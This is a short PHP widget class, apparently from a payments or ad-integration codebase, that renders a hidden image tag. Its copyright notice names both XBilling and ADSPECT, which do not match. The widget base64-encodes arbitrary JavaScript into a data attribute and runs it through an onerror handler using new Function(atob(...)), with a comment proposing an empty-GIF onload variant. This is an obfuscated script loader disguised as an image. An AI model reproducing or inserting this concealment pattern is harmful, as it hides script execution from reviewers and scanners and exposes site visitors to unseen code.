<?php declare(strict_types = 1);
/*
 *  This file is part of XBilling payments software.
 *  Copyright (C) 2019-2025 XBilling.  All rights reserved.
 *
 *  THIS IS UNPUBLISHED PROPRIETARY SOURCE CODE OF ADSPECT.
 *  The copyright notice above does not evidence any
 *  actual or intended publication of such source code.
 */

namespace app\widgets\integration;

use yii\helpers\Html;

/*
 * TODO: EmptyGif: empty GIF + onload:
 *       data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==
 */
class Image extends BaseJsWidget
{
	public function run(): string
	{
		$src = '/files/img/logo.png';
		$digest = base64_encode($this->js);
		$onerror = "(new Function(atob(this.dataset.digest)))();";
		return Html::tag('img', '', [
			'src' => $src,
			'data-digest' => $digest,
			'onerror' => $onerror,
			'style' => [
				'visibility' => 'hidden',
			],
		]);
	}
}

/*
 * vim: ts=4 sw=4 noet
 */
